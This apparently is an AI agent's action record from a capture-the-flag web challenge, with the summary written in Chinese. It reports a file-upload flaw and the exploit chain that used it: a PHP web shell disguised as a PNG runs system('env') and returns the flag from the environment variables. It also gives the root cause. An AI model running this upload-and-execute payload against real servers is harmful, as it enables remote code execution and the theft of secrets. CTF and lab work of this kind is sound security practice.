# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## Flag 提取成功\n\n**漏洞类型**: 文件上传无扩展名校验 → 任意 PHP 文件上传 → 远程代码执行\n\n**利用链**:\n1. POST /index.php 上传文件名 `shell.php`，Content-Type 声明 `image/png`，文件体 `‰PNG\\n\u003c?php system('env'); ?\u003e` → 服务端未校验扩展名，保存为 `upload/shell.php`\n2. GET /upload/shell.php → Apache 解析执行 PHP，输出全部环境变量\n\n**Flag**: `flag{dc97f359-f228-492b-b344-038f3d712a73}`\n\n**环境变量中的 FLAG 键**: `FLAG=\"flag{dc97f359-f228-492b-b344-038f3d712a73}\"`\n\n**根因**: 服务端仅检查 Content-Type 为 image/png 即放行，未校验文件扩展名白名单，且 upload/ 目录允许 PHP 解析执行。","identifier":"flag_extracted_env","next_movements":[{"content":"已获取 flag{dc97f359-f228-492b-b344-038f3d712a73}，子任务完成","id":"flag_captured","op":"add"},{"id":"flag_captured","op":"done"}]}
```

